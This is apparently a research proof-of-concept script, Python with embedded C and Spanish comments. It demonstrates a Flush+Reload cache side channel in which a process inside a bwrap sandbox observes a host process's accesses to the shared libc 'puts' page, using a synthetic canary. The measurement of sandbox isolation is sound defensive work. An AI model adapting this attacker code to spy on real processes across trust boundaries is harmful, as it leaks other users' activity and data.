#!/usr/bin/env python3
# Copyright 2026 Mauro Javier Silva
# SPDX-License-Identifier: Apache-2.0
"""sidechannel_crossdomain_bwrap.py — PoC cross-domain de canal lateral de cache (escenario A).

Implementa el diseño `docs/sidechannel_crossdomain_poc.md` §4: demuestra que un proceso DENTRO de
bwrap (`run_sandboxed`) puede observar, vía Flush+Reload, el acceso a un canario sintético que hace
un proceso en el HOST. El hecho habilitante: bwrap ro-bindea `/usr` y `/lib`, así que el victim
(host) y el attacker (bwrap) mapean las MISMAS páginas físicas de libc (`puts`).

NO es un gate de regresión de la suite (medición hardware/timing-dependiente, §8 "tarea distinta"):
es evidencia reproducible con condiciones de validez. Skip (exit 0) sin gcc/bwrap o no-x86.

Mecánica: el victim toca `puts` en loop (bit=1) o no (bit=0); el attacker en bwrap flushea `puts`,
espera 200µs y mide el reload. bit=1 => reload rápido (re-cacheado), bit=0 => lento. La diferencia
de latencia es la fuga.
"""
import os
import shutil
import statistics
import subprocess
import sys
import tempfile
import time

SCRIPTS = os.path.dirname(os.path.abspath(__file__))
if SCRIPTS not in sys.path:
    sys.path.insert(0, SCRIPTS)

import sandbox as SBOX  # noqa: E402
from sidechannel_flush_reload import validity_conditions, kernel_mitigations  # noqa: E402

# victim (host): toca `puts` en loop si bit=1, si no duerme. `cpu` = pinning best-effort.
VICTIM_C = r'''
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <dlfcn.h>
#include <unistd.h>
#include <time.h>
#include <sched.h>
int main(int argc, char **argv) {
    int bit = (argc > 1) ? atoi(argv[1]) : 1;
    int seconds = (argc > 2) ? atoi(argv[2]) : 3;
    int cpu = (argc > 3) ? atoi(argv[3]) : -1;
    if (cpu >= 0) { cpu_set_t s; CPU_ZERO(&s); CPU_SET(cpu, &s); sched_setaffinity(0, sizeof(s), &s); }
    void *target = dlsym(RTLD_DEFAULT, "puts");
    if (!target) { fprintf(stderr, "no puts\n"); return 2; }
    volatile char c = *(volatile char *)target; (void)c;
    if (bit) {
        time_t end = time(NULL) + seconds;
        while (time(NULL) < end) { volatile char c2 = *(volatile char *)target; (void)c2; }
    } else {
        sleep(seconds);
    }
    return 0;
}
'''

# attacker (bwrap): flushea `puts`, espera 200us, mide reload. `cpu` = pinning best-effort.
ATTACKER_C = r'''
#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <dlfcn.h>
#include <unistd.h>
#include <sched.h>
#include <x86intrin.h>
static inline uint64_t reload(void *p) {
    unsigned aux; uint64_t t0, t1;
    _mm_mfence();
    t0 = __rdtscp(&aux); asm volatile("lfence" ::: "memory");
    volatile uint8_t v = *(volatile uint8_t *)p;
    asm volatile("lfence" ::: "memory"); t1 = __rdtscp(&aux); (void)v;
    return t1 - t0;
}
int main(int argc, char **argv) {
    int cycles = (argc > 1) ? atoi(argv[1]) : 2000;
    int cpu = (argc > 2) ? atoi(argv[2]) : -1;
    if (cpu >= 0) { cpu_set_t s; CPU_ZERO(&s); CPU_SET(cpu, &s); sched_setaffinity(0, sizeof(s), &s); }
    void *target = dlsym(RTLD_DEFAULT, "puts");
    if (!target) { fprintf(stderr, "no puts\n"); return 2; }
    long sum = 0; int fast = 0;
    for (int i = 0; i < cycles; i++) {
        _mm_clflush(target); _mm_mfence();
        usleep(200);
        uint64_t d = reload(target);
        sum += d; if (d < 150) fast++;
    }
    printf("cycles=%d fast=%d avg=%ld\n", cycles, fast, sum / cycles);
    return 0;
}
'''


def _compile(gcc, tmp, name, src):
    path = os.path.join(tmp, name)
    with open(path + ".c", "w") as f:
        f.write(src)
    rc = subprocess.run([gcc, "-O2", "-o", path, path + ".c", "-ldl"],
                        capture_output=True, text=True)
    if rc.returncode != 0:
        print("COMPILE FAIL (" + name + "):", rc.stderr.strip()[:500])
        return None
    return path


def _run_round(tmp, victim, bit, cycles):
    """Lanza el victim (host) y corre el attacker en bwrap. Devuelve la latencia media (avg)."""
    v = subprocess.Popen([victim, str(bit), "3", "0"])   # victim pinneado a cpu 0
    time.sleep(0.4)
    r = SBOX.run_sandboxed(tmp, ["/work/attacker", str(cycles), "1"], timeout=30)  # attacker cpu 1
    v.wait()
    for part in ((r.stdout or "") + (r.stderr or "")).split():
        if part.startswith("avg="):
            try:
                return float(part.split("=")[1])
            except ValueError:
                return None
    return None


def main():
    gcc = shutil.which("gcc")
    if gcc is None:
        print("SKIP: gcc ausente (dependencia del PoC cross-domain)")
        return 0
    if not SBOX.sandbox_available():
        print("SKIP: bwrap ausente (dependencia del PoC cross-domain)")
        return 0
    if os.uname().machine not in ("x86_64", "amd64"):
        print("SKIP: arquitectura sin clflush/rdtsc (dependencia del PoC)")
        return 0

    tmp = tempfile.mkdtemp(prefix="hcma_xd_")
    victim = _compile(gcc, tmp, "victim", VICTIM_C)
    attacker = _compile(gcc, tmp, "attacker", ATTACKER_C)
    if not victim or not attacker:
        shutil.rmtree(tmp, ignore_errors=True)
        return 1

    rounds = 3
    L1, L0 = [], []
    for _ in range(rounds):
        a1 = _run_round(tmp, victim, 1, 2000)
        a0 = _run_round(tmp, victim, 0, 2000)
        if a1 is not None:
            L1.append(a1)
        if a0 is not None:
            L0.append(a0)

    shutil.rmtree(tmp, ignore_errors=True)

    print("=== Evidencia: canal lateral de cache cross-domain (bwrap -> host, Flush+Reload) ===")
    print("tipo: exposición cross-domain (fuga de cache entre dominios de confianza)")
    for k, v in validity_conditions().items():
        print(f"condicion {k}: {v}")
    print("mitigaciones kernel:")
    for k, v in kernel_mitigations().items():
        print(f"  {k}: {v}")
    print("setup: victim host (cpu 0) toca 'puts' si bit=1 · attacker bwrap (cpu 1) flushea+mide")
    print(f"avg reload victim TOUCHING (bit=1): {['%.0f' % x for x in L1]}")
    print(f"avg reload victim IDLE    (bit=0): {['%.0f' % x for x in L0]}")

    if not L1 or not L0:
        print("interpretacion: no se pudo medir (fallo del harness)")
        return 1
    med1 = statistics.median(L1)
    med0 = statistics.median(L0)
    gap = med0 - med1
    observable = gap > 100.0  # reload no cacheado es >100 ciclos más lento que cacheado
    print(f"mediana: bit1={med1:.0f} ciclos · bit0={med0:.0f} ciclos · gap={gap:.0f} ciclos")
    print(f"interpretacion: canal cross-domain OBSERVABLE={observable} (gap {gap:.0f} > 100 ciclos)")
    print("alcance: host único, bwrap<->host vía libc compartida. NO demuestra guest<->host (escenario B).")
    return 0 if observable else 1


if __name__ == "__main__":
    sys.exit(main())
